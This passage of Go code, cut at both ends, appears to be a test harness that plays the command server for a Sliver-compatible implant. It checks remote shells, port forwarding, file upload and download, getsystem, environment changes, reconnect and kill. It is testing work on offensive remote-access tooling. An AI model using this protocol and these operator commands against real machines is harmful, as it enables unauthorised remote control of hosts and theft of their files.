		st.Close()
		fmt.Printf("TUNNEL BIND sent: tunnel=%d\n", pfTunnel)
	} else {
		log.Printf("tunnel bind write failed: %v", err)
	}
	pfReq := append(protoStr(3, "127.0.0.1"), appendUvarint(nil, 1<<3)...)
	pfReq = appendUvarint(pfReq, uint64(echoPort))
	pfReq = append(pfReq, appendUvarint(nil, 8<<3)...)
	pfReq = appendUvarint(pfReq, pfTunnel)
	if _, pfBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 55, 80, pfReq, 81); err != nil {
		log.Printf("portfwd failed: %v (echo %s)", err, echoAddr)
	} else {
		_, pf := envelopeFields(pfBody[3])
		fmt.Printf("PORTFWD ok: host=%q port=%d tunnel=%d\n", string(pf[3]), pf[1], pf[8])
		// Send an HTTP request through the tunnel and read the response.
		req := []byte("GET / HTTP/1.0\r\nHost: x\r\n\r\n")
		td := append(protoStrBytes(1, req), appendUvarint(nil, 8<<3)...)
		td = appendUvarint(td, pfTunnel)
		env := makeEnvelope(56, 22, td)
		if st, err := sess.OpenStream(); err == nil {
			_ = writeFrame(st, rawSignature(serverPriv, serverPub, env), env)
		}
		respText := ""
		for i := 0; i < 20 && !strings.Contains(respText, "hello-portfwd"); i++ {
			rs, err := sess.AcceptStream()
			if err != nil {
				break
			}
			_, envOut, err := readFrame(rs)
			if err != nil {
				break
			}
			v, b := envelopeFields(envOut)
			if v[2] == 22 {
				_, db := envelopeFields(b[3])
				respText += string(db[1])
			}
			rs.Close()
		}
		fmt.Printf("PORTFWD DATA: %q\n", strings.TrimSpace(respText))
	}

	// Server initiated stream with a message type the implant does not implement
	// (MsgType 200): it must answer Envelope{ID, UnknownMessageType:true}.
	unknown := []byte{0x08, 0xb9, 0x60, 0x10, 0xc8, 0x01, 0x1a, 0x01, 0x78}
	if _, resp, err := rawExchange(sess, serverPriv, serverPub, clientPub, unknown); err != nil {
		log.Printf("unknown-type roundtrip failed: %v", err)
	} else {
		v, _ := envelopeFields(resp)
		fmt.Printf("IMPLANT REPLY ok: type=%d id=%d unknown-type=%d\n", v[2], v[1], v[4])
	}
	// Shell: ShellReq(20) -> Shell(21){Pid, TunnelID}, then TunnelData(22) both ways.
	clientTunnel := uint64(0xAABBCCDD)
	shReq := append(protoStr(1, cmdExe), appendUvarint(nil, 8<<3)...)
	shReq = appendUvarint(shReq, clientTunnel)
	if _, shBody, err := rpcCall(sess, serverPriv, serverPub, clientPub, 52, 20, shReq, 21); err != nil {
		log.Printf("shell failed: %v", err)
	} else {
		sv, sb := envelopeFields(shBody[3])
		tunnel := sv[8]
		_, shr := envelopeFields(sb[9])
		fmt.Printf("SHELL ok: pid=%d tunnel=%d (client asked %d) err=%q\n", sv[3], tunnel, clientTunnel, string(shr[1]))
		stdin := append(protoStrBytes(1, []byte("dir C:\\Windows\\System32\r\necho 涓枃娴嬭瘯\r\necho after-big\r\n")), appendUvarint(nil, 8<<3)...)
		stdin = appendUvarint(stdin, tunnel)
		env := makeEnvelope(53, 22, stdin)
		st, err := sess.OpenStream()
		if err == nil {
			_ = writeFrame(st, rawSignature(serverPriv, serverPub, env), env)
		}
		out := ""
		firstSeq := int64(-1)
		var ackSeen uint64
		frames := 0
		// Bound the whole stage: AcceptStream has no deadline, so a peer that
		// sends nothing used to hang the harness forever.
		shellBudget := time.AfterFunc(90*time.Second, func() { _ = sess.Close() })
		for i := 0; i < 2000 && !strings.Contains(out, "after-big"); i++ {
			rs, err := sess.AcceptStream()
			if err != nil {
				break
			}
			_, envOut, err := readFrame(rs)
			if err != nil {
				rs.Close()
				break
			}
			v, b := envelopeFields(envOut)
			if v[2] == 22 {
				frames++
				tv, db := envelopeFields(b[3])
				// Ack and Data coexist: the operator client only treats a frame as
				// a pure acknowledgement when it is empty (client/core/tunnel.go).
				if tv[4] != 0 {
					ackSeen = tv[4]
				}
				if len(db[1]) != 0 {
					if firstSeq < 0 {
						firstSeq = int64(tv[3])
					}
					out += string(db[1])
				}
			}
			rs.Close()
		}
		shellBudget.Stop()
		fmt.Printf("SHELL OUT (first-seq=%d, ack=%d, frames=%d, big-output-ok=%v, chinese-ok=%v, bytes=%d)\n",
			firstSeq, ackSeen, frames, len(out) > 4096,
			strings.Contains(out, "\u4e2d\u6587\u6d4b\u8bd5") || strings.Contains(out, "\xd6\xd0\xce\xc4\xb2\xe2\xca\xd4"), len(out))
		/* Out-of-order inbound frames: send seq 0, then 2, then 1. The implant must
		 * cache 2, apply 1 and drain 2 in order - before the cache existed, seq 2 was
		 * dropped as a gap and the tunnel went silent for good. */
		oooSequence := []struct {
			seq  uint64
			line string
		}{
			{1, "echo order-first\r\n"}, /* seq 0 was consumed by the dir blob above */
			{3, "echo order-third\r\n"},
			{2, "echo order-second\r\n"},
		}
		oooOut := ""
		for _, f := range oooSequence {
			payload := protoStrBytes(1, []byte(f.line))
			payload = appendUvarint(payload, 3<<3) // Sequence
			payload = appendUvarint(payload, f.seq)
			payload = appendUvarint(payload, 8<<3) // TunnelID
			payload = appendUvarint(payload, tunnel)
			oooEnv := makeEnvelope(60+f.seq, 22, payload)
			if os, oerr := sess.OpenStream(); oerr == nil {
				_ = writeFrame(os, rawSignature(serverPriv, serverPub, oooEnv), oooEnv)
			}
			time.Sleep(300 * time.Millisecond)
		}
		oooBudget := time.AfterFunc(20*time.Second, func() { _ = sess.Close() })
		for i := 0; i < 400; i++ {
			rs, err := sess.AcceptStream()
			if err != nil {
				break
			}
			_, envOut, err := readFrame(rs)
			if err != nil {
				rs.Close()
				break
			}
			v2, b2 := envelopeFields(envOut)
			if v2[2] == 22 {
				_, db2 := envelopeFields(b2[3])
				if len(db2[1]) != 0 {
					oooOut += string(db2[1])
				}
			}
			rs.Close()
			if strings.Contains(oooOut, "order-third") && strings.Contains(oooOut, "order-second") {
				break
			}
		}
		oooBudget.Stop()
		idxFirst := strings.Index(oooOut, "order-first")
		idxSecond := strings.Index(oooOut, "order-second")
		idxThird := strings.Index(oooOut, "order-third")
		if idxFirst >= 0 && idxSecond > idxFirst && idxThird > idxSecond {
			fmt.Printf("P2 SHELL order ok: out-of-order frames (1,3,2) delivered in order\n")
		} else {
			fmt.Printf("P2 SHELL order FAIL: first=%d second=%d third=%d out=%q\n", idxFirst,
				idxSecond, idxThird, oooOut)
		}

		/* Shell over a PTY. EnablePTY=1 asks for a terminal instead of pipes; which
		 * carrier answers is the implant's decision, so the response's EnablePTY says
		 * it and the assertions below only demand what that answer implies:
		 *   - always: the tunnel carries keystrokes both ways (echo round trip);
		 *   - carrier=PTY: ShellResizeReq(50x132) is honoured - checked from inside
		 *     the shell with "mode con", which reports the console the child sees.
		 * A host that cannot carry a PTY child's stdio (ConPTY builds that withhold
		 * the stream, machines whose security tooling rewrites CreateProcess) must
		 * answer EnablePTY=0 and still deliver a working shell - never a silent one. */
		ptyTunnel := uint64(0xAABBCC22)
		ptyReq := append(protoStr(1, cmdExe), protoVarint(2, 1)...) // Path, EnablePTY
		ptyReq = append(ptyReq, protoVarint(4, 30)...)              // Rows
		ptyReq = append(ptyReq, protoVarint(5, 100)...)             // Cols
		ptyReq = append(ptyReq, protoVarint(8, ptyTunnel)...)       // TunnelID
		ptyFail := func(format string, a ...interface{}) {
			fmt.Printf("P2 SHELL-PTY FAIL: %s\n", fmt.Sprintf(format, a...))
		}
		// One blob of operator keystrokes on the PTY tunnel (TunnelData to the implant).
		ptySend := func(seq uint64, stdin string) {
			payload := protoStrBytes(1, []byte(stdin))
			payload = appendUvarint(payload, 3<<3) // Sequence
			payload = appendUvarint(payload, seq)
			payload = appendUvarint(payload, 8<<3) // TunnelID
			payload = appendUvarint(payload, ptyTunnel)
			env := makeEnvelope(90+seq, 22, payload)
			if st, serr := sess.OpenStream(); serr == nil {
				_ = writeFrame(st, rawSignature(serverPriv, serverPub, env), env)
			}
		}
		// Console text for this tunnel only, matched after escape sequences are
		// stripped (a PTY renderer interleaves cursor/colour control with the text).
		ptyRead := func(marker string, budget time.Duration) (string, int) {
			text := ""
			frames := 0
			stop := time.AfterFunc(budget, func() { _ = sess.Close() })
			for frames < 400 {
				rs, aerr := sess.AcceptStream()
				if aerr != nil {
					break
				}
				_, envOut, rerr := readFrame(rs)
				rs.Close()
				if rerr != nil {
					break
				}
				v, b := envelopeFields(envOut)
				if v[2] != 22 || firstVarint(b[3], 8) != ptyTunnel {
					continue // another tunnel's frame (portfwd, the piped shell)
				}
				if _, db := envelopeFields(b[3]); len(db[1]) != 0 {
					text += string(db[1])
					frames++
				}
				if marker != "" && strings.Contains(stripANSI(text), marker) {
					break
				}
			}
			stop.Stop()
			return text, frames
		}
		if _, pb, perr := rpcCall(sess, serverPriv, serverPub, clientPub, 61, 20, ptyReq, 21); perr != nil {
			ptyFail("ShellReq(EnablePTY=1) no response: %v", perr)
		} else if pe := responseErr(pb[3]); pe != "" {
			ptyFail("ShellReq(EnablePTY=1) refused: %s", pe)
		} else {
			carrier := firstVarint(pb[3], 2)
			ptyPid := firstVarint(pb[3], 3)
			ptyGot := firstVarint(pb[3], 8)
			switch {
			case ptyGot != ptyTunnel:
				ptyFail("TunnelID=%#x, asked %#x", ptyGot, ptyTunnel)
			case ptyPid == 0:
				ptyFail("Pid=0")
			default:
				ptySend(0, "echo pty-echo-ok\r\n")
				echoed, echoFrames := ptyRead("pty-echo-ok", 20*time.Second)
				if !strings.Contains(stripANSI(echoed), "pty-echo-ok") {
					ptyFail("no echo on the tunnel (carrier=%d, %d frame(s)): %q", carrier, echoFrames,
						strings.TrimSpace(stripANSI(echoed)))
				} else if carrier == 0 {
					fmt.Printf("P2 SHELL-PTY ok: EnablePTY=1 answered carrier=pipes (host cannot carry a "+
						"PTY child's stdio), pid=%d, echo round trip %d frame(s)\n", ptyPid, echoFrames)
				} else {
					// Geometry: spawn 30x100, then ShellResizeReq 50x132. "mode con" is the
					// child's own view of the console it is attached to.
					resize := append(protoVarint(1, 50), protoVarint(2, 132)...)
					resize = append(resize, protoVarint(8, ptyTunnel)...)
					if _, rb, rerr := rpcCall(sess, serverPriv, serverPub, clientPub, 63, 135, resize, 0); rerr != nil {
						ptyFail("ShellResizeReq no response: %v", rerr)
					} else if re := responseErr(rb[3]); re != "" {
						ptyFail("ShellResizeReq refused: %s", re)
					} else {
						ptySend(1, "mode con\r\n")
						geo, geoFrames := ptyRead("Columns:", 20*time.Second)
						geo = stripANSI(geo)
						cols, colsOK := consoleGeometry(geo, "Columns:")
						rows, rowsOK := consoleGeometry(geo, "Lines:")
						if !colsOK || !rowsOK {
							ptyFail("mode con printed no geometry (%d frame(s)): %q", geoFrames,
								strings.TrimSpace(geo))
						} else if rows != 50 || cols != 132 {
							ptyFail("geometry after ShellResizeReq(50x132) is %dx%d", cols, rows)
						} else {
							fmt.Printf("P2 SHELL-PTY ok: EnablePTY=1 answered carrier=pty, pid=%d, echo "+
								"round trip %d frame(s), geometry 132x50 honoured\n", ptyPid, echoFrames)
						}
					}
				}
			}
			ptyClose := makeEnvelope(64, 23, appendUvarint(appendUvarint(nil, 8<<3), ptyTunnel))
			if cs, cerr := sess.OpenStream(); cerr == nil {
				_ = writeFrame(cs, rawSignature(serverPriv, serverPub, ptyClose), ptyClose)
			}
		}

		closeEnv := makeEnvelope(54, 23, appendUvarint(appendUvarint(nil, 8<<3), tunnel))
		if cs, cerr := sess.OpenStream(); cerr == nil {
			_ = writeFrame(cs, rawSignature(serverPriv, serverPub, closeEnv), closeEnv)
		}
	}

	/* KillSessionReq: the implant answers nothing and exits within a second (the
	 * Go reference sleeps 1 s then os.Exit(0)). Once it is gone the yamux session
	 * dies, which CloseChan reports - that is the assertion. Only from the second
	 * connection on, so the first full RPC round (including the 400+ frame shell)
	 * has already been exercised. */
	round := atomic.AddInt32(&sessionRounds, 1)
	/* P2 commands: env set/unset, chown, procdump. Runs before the kill below so
	 * the first round (full RPC script + shell) keeps its coverage. */
	p0Checks(sess, serverPriv, serverPub, clientPub, round)
	p2Checks(sess, serverPriv, serverPub, clientPub, round)
	// --- v0.28 W4a: soak ------------------------------------------------------------------
	// A leak shows up as monotonic growth across hundreds of ticks, which no short test can see.
	// The peer drives the traffic because it is the only component that speaks the protocol; the
	// harness samples the implant's RSS and handle count while this loop runs.
	if soakMinutes > 0 {
		deadline := time.Now().Add(time.Duration(soakMinutes) * time.Minute)
		tick := 0
		fmt.Printf("SOAK begin: %d min, every %d s (sampling should start after warm-up)\n",
			soakMinutes, soakInterval)
		for time.Now().Before(deadline) {
			tick++
			nonce := uint64(70000 + tick)
			pingBody := appendUvarint(appendUvarint(nil, 1<<3), nonce) // Ping{Nonce}
			if body, err := rpcCallRaw(sess, serverPriv, serverPub, clientPub,
				uint64(20000+tick), 3, pingBody, 3); err != nil {
				fmt.Printf("SOAK tick %d FAIL ping: %v\n", tick, err)
				break
			} else if v, _ := envelopeFields(body); v[1] != nonce {
				fmt.Printf("SOAK tick %d FAIL ping: nonce %d, want %d\n", tick, v[1], nonce)
				break
			}
			if _, err := rpcCallRaw(sess, serverPriv, serverPub, clientPub, uint64(30000+tick), 5,
				protoSub(1, []byte(".")), 6); err != nil {
				fmt.Printf("SOAK tick %d FAIL ls: %v\n", tick, err)
				break
			}
			fmt.Printf("SOAK tick %d ok\n", tick)
			time.Sleep(time.Duration(soakInterval) * time.Second)
		}
		fmt.Printf("SOAK done: %d tick(s)\n", tick)
	}

	dsp := newRouter(sess)
	execwConcurrencyCheck(dsp, sess, serverPriv, serverPub, clientPub, round)
	if round >= 2 {
		// Tail-only: the serial parts above are finished, so the router can own AcceptStream
		// without orphaning an accept goroutine (docs/refactor/31-code-audit.md 4.51).
		concurrencyCheck(dsp, sess, serverPriv, serverPub, clientPub, round)
	}
	// --- v0.28 W4a C3: force a reconnect ------------------------------------------------------
	// Same process, dropped transport: the implant must reconnect and keep working. The env var set
	// in the first round proves the process did not restart underneath us.
	if dropRounds > 0 {

		if round <= int32(dropRounds) {
			// Close the transport too: closing only the yamux session leaves the TCP connection
			// half-open, the implant keeps waiting on it instead of redialling, and its reconnect
			// attempts then fail and back off (observed: 60 -> 120 -> 240 s and never returning).
			fmt.Printf("RECONNECT round %d: dropping the link so the implant reconnects\n", round)
			_ = sess.Close()
			_ = conn.Close()
			return
		}
		// The reconnected session is exercised by this very round: the full check script runs again
		// (all the P0/P2 markers above). An extra ping here raced with the harness tearing the
		// implant down and produced a false failure, so the round itself is the evidence.
		fmt.Printf("RECONNECT ok: round %d after %d drop(s), full checks re-ran\n", round, dropRounds)
		return
	}

	if round >= 2 {
		killEnv := makeEnvelope(600, 4, appendUvarint(appendUvarint(nil, 1<<3), 1))
		if ks, kerr := sess.OpenStream(); kerr == nil {
			_ = writeFrame(ks, rawSignature(serverPriv, serverPub, killEnv), killEnv)
			_ = ks.Close()
		}
		select {
		case <-sess.CloseChan():
			fmt.Printf("KILL ok: the implant exited after KillSessionReq\n")
		case <-time.After(15 * time.Second):
			fmt.Printf("KILL failed: the implant is still connected 15s after KillSessionReq\n")
		}
	}
}

// setenvLongValueCheck exercises the two setenv edges the console cannot reach with a short
// value: Windows allows 32767 characters per value (the implant used to reject anything past
// 4096 as "missing variable"), and a request with only a Key has to say what is missing.
func setenvLongValueCheck(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey,
	marker string) string {
	longKey := marker + "_LONG"
	longValue := strings.Repeat("L", 5000)
	envVar := protoSub(1, []byte(longKey))
	envVar = append(envVar, protoSub(2, []byte(longValue))...)
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 910, 68, protoSub(1, envVar), 69); err != nil {
		return fmt.Sprintf("long value: transport: %v", err)
	} else if e := responseErr(body); e != "" {
		return fmt.Sprintf("long value refused: %s", e)
	}
	if _, body, err := rpcCall(sess, priv, pub, clientPub, 911, 66, protoStr(1, longKey), 67); err != nil {
		return fmt.Sprintf("reading the long value back: %v", err)
	} else if v, found := envValue(body[3], longKey); !found || len(v) != len(longValue) {
		return fmt.Sprintf("long value came back as %d bytes (listed=%v), want %d", len(v), found, len(longValue))
	}
	// A Key without a Value is a legal request: the Go handler calls os.Setenv(key, "") and the
	// console cannot produce it anyway. On Windows that removes the variable, so env answers with
	// an empty entry - which is exactly what the ENV assertion pins.
	emptyKey := marker + "_NOVALUE"
	keyOnly := protoSub(1, []byte(emptyKey))
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 912, 68, protoSub(1, keyOnly), 69); err != nil {
		return fmt.Sprintf("key without value: transport: %v", err)
	} else if e := responseErr(body); e != "" {
		return fmt.Sprintf("key without value refused: %s", e)
	}
	if _, body, err := rpcCall(sess, priv, pub, clientPub, 913, 66, protoStr(1, emptyKey), 67); err != nil {
		return fmt.Sprintf("reading the key-only variable back: %v", err)
	} else if v, found := envValue(body[3], emptyKey); !found || v != "" {
		return fmt.Sprintf("key without value came back as %q (listed=%v), want an empty value", v, found)
	}
	// Garbage on the wire is the malformed case: it must name the fields and the limits instead of
	// blaming a missing variable.
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 914, 68, []byte{0x07}, 69); err != nil {
		return fmt.Sprintf("garbage request: transport: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, "malformed") || !strings.Contains(e, "32768") {
		return fmt.Sprintf("garbage request said %q, want the malformed-request field list", e)
	}
	return ""
}

// unsetenvEdges covers what the child-environment check cannot see: os.Unsetenv treats a name
// that was never set as a successful no-op, a malformed request must name the field, and Windows
// removes the variable regardless of the case the operator typed.
func unsetenvEdges(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey) string {
	never := "SLIVER_W33_NEVER_SET_UNSET"
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 920, 85, protoSub(1, []byte(never)), 85); err != nil {
		return fmt.Sprintf("unset of a never-set name: transport: %v", err)
	} else if e := responseErr(body); e != "" {
		return fmt.Sprintf("unset of a never-set name refused: %s", e)
	}
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 921, 85, []byte{0x07}, 85); err != nil {
		return fmt.Sprintf("malformed unset: transport: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, "malformed") || !strings.Contains(e, "Name") {
		return fmt.Sprintf("malformed unset said %q, want the field list", e)
	}
	if runtime.GOOS == "windows" {
		const key = "SLIVER_W33_CASE"
		envVar := protoSub(1, []byte(key))
		envVar = append(envVar, protoSub(2, []byte("v"))...)
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 922, 68, protoSub(1, envVar), 69); err != nil {
			return fmt.Sprintf("case setup: transport: %v", err)
		} else if e := responseErr(body); e != "" {
			return fmt.Sprintf("case setup refused: %s", e)
		}
		// Unset with the lower-case spelling: on Windows it is the same variable.
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 923, 85, protoSub(1, []byte(strings.ToLower(key))), 85); err != nil {
			return fmt.Sprintf("case unset: transport: %v", err)
		} else if e := responseErr(body); e != "" {
			return fmt.Sprintf("case unset refused: %s", e)
		}
		if _, body, err := rpcCall(sess, priv, pub, clientPub, 924, 66, protoStr(1, key), 67); err != nil {
			return fmt.Sprintf("case verify: %v", err)
		} else if v, found := envValue(body[3], key); !found || v != "" {
			return fmt.Sprintf("%s still reads %q after a lower-case unset (listed=%v)", key, v, found)
		}
	}
	return ""
}

// reconfigureReconnect asks the implant to use a 1 s reconnect interval (ReconfigureReq field 1 is
// ReconnectIntervalNs, a varint holding nanoseconds).
func reconfigureReconnect(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey) {
	body := appendUvarint(appendUvarint(nil, 1<<3), 1000000000) // 1e9 ns
	if _, err := rpcCallRaw(sess, priv, pub, clientPub, 88000, 83, body, 84); err != nil {
		fmt.Printf("RECONNECT note: could not reconfigure the interval (%v); falling back to default\n", err)
	} else {
		fmt.Printf("RECONNECT: reconnect interval set to 1 s for this test\n")
	}
}

// acceptCount counts accepted connections; the harness waits on it instead of guessing how
// long a reconnect will take (v0.28 W4a C3).
var acceptCount int32

// psFieldStats walks Ps.Processes (repeated ProcessInfo) and counts how many entries carry a
// non-empty Owner (field 4), CmdLine (field 6) and Arch (field 7).
func psFieldStats(ps []byte) (owners, cmds, archs, total int) {
	i := 0
	for i < len(ps) {
		key, n := binary.Uvarint(ps[i:])
		if n <= 0 {
			break
		}
		i += n
		field, wire := key>>3, key&7
		if wire != 2 {
			if wire == 0 {
				_, n2 := binary.Uvarint(ps[i:])
				if n2 <= 0 {
					break
				}
				i += n2
			}
			continue
		}
		l, n2 := binary.Uvarint(ps[i:])
		if n2 <= 0 {
			break
		}
		i += n2
		if i+int(l) > len(ps) {
			break
		}
		entry := ps[i : i+int(l)]
		i += int(l)
		if field != 1 {
			continue
		}
		total++
		j := 0
		for j < len(entry) {
			k, kn := binary.Uvarint(entry[j:])
			if kn <= 0 {
				break
			}
			j += kn
			f, w := k>>3, k&7
			if w != 2 {
				if w == 0 {
					_, jn := binary.Uvarint(entry[j:])
					if jn <= 0 {
						break
					}
					j += jn
				}
				continue
			}
			sl, sn := binary.Uvarint(entry[j:])
			if sn <= 0 {
				break
			}
			j += sn
			if j+int(sl) > len(entry) {
				break
			}
			val := entry[j : j+int(sl)]
			j += int(sl)
			if len(val) == 0 {
				continue
			}
			switch f {
			case 4:
				owners++
			case 6:
				cmds++
			case 7:
				archs++
			}
		}
	}
	return owners, cmds, archs, total
}

// netstatProtoStats counts Socket entries and how many carry proto "udp" (field 6 of Socket, which is
// repeated as field 1 of Netstat).
func netstatProtoStats(ns []byte) (total, udp int) {
	i := 0
	for i < len(ns) {
		key, n := binary.Uvarint(ns[i:])
		if n <= 0 {
			break
		}
		i += n
		field, wire := key>>3, key&7
		if wire != 2 {
			if wire == 0 {
				_, n2 := binary.Uvarint(ns[i:])
				if n2 <= 0 {
					break
				}
				i += n2
			}
			continue
		}
		l, n2 := binary.Uvarint(ns[i:])
		if n2 <= 0 {
			break
		}
		i += n2
		if i+int(l) > len(ns) {
			break
		}
		entry := ns[i : i+int(l)]
		i += int(l)
		if field != 1 {
			continue
		}
		total++
		j := 0
		for j < len(entry) {
			k, kn := binary.Uvarint(entry[j:])
			if kn <= 0 {
				break
			}
			j += kn
			f, w := k>>3, k&7
			if w != 2 {
				if w == 0 {
					_, jn := binary.Uvarint(entry[j:])
					if jn <= 0 {
						break
					}
					j += jn
				}
				continue
			}
			sl, sn := binary.Uvarint(entry[j:])
			if sn <= 0 {
				break
			}
			j += sn
			if j+int(sl) > len(entry) {
				break
			}
			val := entry[j : j+int(sl)]
			j += int(sl)
			if f == 6 && string(val) == "udp" {
				udp++
			}
		}
	}
	return total, udp
}

// tunnelRoundTrip sends one TunnelData frame and reads frames until the payload comes back. The
// implant answers on the same stream, but the echo may arrive after an ack, so frames are inspected
// rather than assuming the first one carries data.
func tunnelRoundTrip(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey,
	td []byte, want string) (string, error) {
	stream, err := sess.OpenStream()
	if err != nil {
		return "", err
	}
	env := makeEnvelope(761, 22, td)
	if err := writeFrame(stream, rawSignature(priv, pub, env), env); err != nil {
		return "", err
	}

	// The implant relays with its own stream (the session's send path opens a new one per message),
	// so reading only our write stream saw nothing while the implant was clearly sending 52 bytes.
	type result struct {
		data string
		err  error
	}
	ch := make(chan result, 1)
	go func() {
		st, aerr := sess.AcceptStream()
		if aerr != nil {
			ch <- result{"", aerr}
			return
		}
		var collected []byte
		for {
			_, frame, rerr := readFrame(st)
			if rerr != nil {
				ch <- result{string(collected), nil}
				return
			}
			_, fields := envelopeFields(frame)
			if data, ok := fields[3]; ok && len(data) > 0 {
				collected = append(collected, data...)
				if strings.Contains(string(collected), want) {
					ch <- result{string(collected), nil}
					return
				}
			}
		}
	}()
	select {
	case r := <-ch:
		return r.data, r.err
	case <-time.After(10 * time.Second):
		return "", nil
	}
}

// protoBytes encodes a length-delimited bytes field.
func protoBytes(field uint64, b []byte) []byte {
	out := appendUvarint(nil, (field<<3)|2)
	out = appendUvarint(out, uint64(len(b)))
	return append(out, b...)
}

// downloadData returns Download.Data (field 2).
// Download.Data is field 6 (Path=1, Encoder=2, Exists=3, Start=4, Stop=5).
// getsystemBigPayload reproduces the frame the console sends for `getsystem`: a ~300 KiB implant
// payload in one request. The implant must read it (yamux frame + stream window) and answer.
func getsystemBigPayload(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey) string {
	// 9 MiB: over the old 8 MiB envelope cap, under the 64 MiB one.
	payload := bytes.Repeat([]byte{0x41}, 9*1024*1024)
	body := append(protoBytes(1, payload), protoStr(2, "nosuchproc-w33.exe")...)
	_, b, err := rpcCall(sess, priv, pub, clientPub, 900, 32, body, 33)
	if err != nil {
		return fmt.Sprintf("getsystem with a 9 MiB payload: transport: %v", err)
	}
	if e := responseErr(b[3]); e == "" {
		return "getsystem with a 9 MiB payload answered without an error"
	} else if !strings.Contains(e, "getsystem") {
		return fmt.Sprintf("getsystem refusal %q does not name the operation", e)
	}
	return ""
}

// uploadEdges covers the three upload paths the console produces: a UTF-8 member name, a
// directory upload (tar.gz with IsDirectory), and FileName used when the target is a directory.
func uploadEdges(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey) string {
	base := "build/w6-upload"
	_, _, _ = rpcCall(sess, priv, pub, clientPub, 940, 16, protoStr(1, base), 17)

	// 1. UTF-8 name: the implant opens paths through the platform's UTF-8 fopen.
	const uniName = "\u4e2d\u6587-up.txt"
	uniPath := base + "/" + uniName
	body := append(protoStr(1, uniPath), protoStr(5, uniName)...)
	body = append(body, protoBytes(3, []byte("utf8-ok"))...)
	body = append(body, protoVarint(7, 1)...)
	if _, _, err := rpcCall(sess, priv, pub, clientPub, 941, 9, body, 10); err != nil {
		return fmt.Sprintf("utf8 upload: transport: %v", err)
	}
	_, lb, err := rpcCall(sess, priv, pub, clientPub, 942, 5, protoStr(1, base), 6)
	if err != nil {
		return fmt.Sprintf("ls after utf8 upload: %v", err)
	}
	found := false
	for _, fi := range lsFileInfos(lb[3]) {
		if fi.name == uniName {
			found = true
		}
	}
	if !found {
		return fmt.Sprintf("ls does not list %q after the upload", uniName)
	}
	if _, rb, err := rpcCall(sess, priv, pub, clientPub, 943, 7, protoStr(1, uniPath), 8); err != nil {
		return fmt.Sprintf("reading the utf8 file: %v", err)
	} else if got := string(downloadPayload(rb)); got != "utf8-ok" {
		return fmt.Sprintf("utf8 file content is %q, want %q", got, "utf8-ok")
	}

	// 2. FileName: target is an existing directory, the member name comes from FileName.
	if _, ub, err := rpcCall(sess, priv, pub, clientPub, 944, 9, append(append(
		protoStr(1, base), protoStr(5, "by-name.txt")...), protoBytes(3, []byte("named"))...), 10); err != nil {
		return fmt.Sprintf("FileName upload: transport: %v", err)
	} else if e := responseErr(ub[3]); !strings.Contains(e, "exists") && e != "" {
		return fmt.Sprintf("FileName upload said %q", e)
	}
	if _, rb, err := rpcCall(sess, priv, pub, clientPub, 945, 7, protoStr(1, base+"/by-name.txt"), 8); err != nil {
		return fmt.Sprintf("reading the FileName member: %v", err)
	} else if got := string(downloadPayload(rb)); got != "named" {
		return fmt.Sprintf("FileName member is %q, want %q", got, "named")
	}

	// 3. Directory upload: a tar.gz built by the Go writer, IsDirectory set, into a new path.
	var tarBuf bytes.Buffer
	tw := tar.NewWriter(&tarBuf)
	for _, f := range []struct{ name, body string }{{"one.txt", "111"}, {"two.txt", "222"}} {
		if err := tw.WriteHeader(&tar.Header{
			Name: f.name, Mode: 0o644, Size: int64(len(f.body)), Typeflag: tar.TypeReg,
		}); err != nil {
			return fmt.Sprintf("tar header: %v", err)
		}
		if _, err := tw.Write([]byte(f.body)); err != nil {
			return fmt.Sprintf("tar body: %v", err)
		}
	}
	if err := tw.Close(); err != nil {
		return fmt.Sprintf("tar close: %v", err)
	}
	var gzBuf bytes.Buffer
	zw := gzip.NewWriter(&gzBuf)
	if _, err := zw.Write(tarBuf.Bytes()); err != nil {
		return fmt.Sprintf("gzip: %v", err)
	}
	if err := zw.Close(); err != nil {
		return fmt.Sprintf("gzip close: %v", err)
	}
	dirTarget := base + "/unpacked"
	dirBody := append(protoStr(1, dirTarget), protoStr(2, "gzip")...)
	dirBody = append(dirBody, protoBytes(3, gzBuf.Bytes())...)
	dirBody = append(dirBody, protoVarint(6, 1)...)
	dirBody = append(dirBody, protoVarint(7, 1)...) // Overwrite: the harness runs twice
	if _, db, err := rpcCall(sess, priv, pub, clientPub, 946, 9, dirBody, 10); err != nil {
		return fmt.Sprintf("directory upload: transport: %v", err)
	} else if e := responseErr(db[3]); e != "" {
		return fmt.Sprintf("directory upload said %q", e)
	} else if firstVarint(db[3], 2) != 2 {
		return fmt.Sprintf("directory upload wrote %d files, want 2", firstVarint(db[3], 2))
	}
	if _, rb, err := rpcCall(sess, priv, pub, clientPub, 947, 7, protoStr(1, dirTarget+"/two.txt"), 8); err != nil {
		return fmt.Sprintf("reading an unpacked file: %v", err)
	} else if got := string(downloadPayload(rb)); got != "222" {
		return fmt.Sprintf("unpacked two.txt is %q, want %q", got, "222")
	}
	return ""
}

// downloadEdges covers what the console cannot show in one line: a directory has to arrive as a
// readable tar.gz, MaxLines keeps the first N lines, a directory is refused when the command is
// file-only, and a pattern that matches nothing says so.
func downloadEdges(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey) string {
	dir := "build/w5-misc"
	_, db, err := rpcCall(sess, priv, pub, clientPub, 880, 7, protoStr(1, dir), 8)
	if err != nil {
		return fmt.Sprintf("directory download: transport: %v", err)
	}
	if e := responseErr(db[3]); e != "" {
		return fmt.Sprintf("directory download refused: %s", e)
	}
	if firstVarint(db[3], 7) != 1 {
		return "directory download did not set IsDir"
	}
	if enc := firstString(db[3], 2); enc != "gzip" {
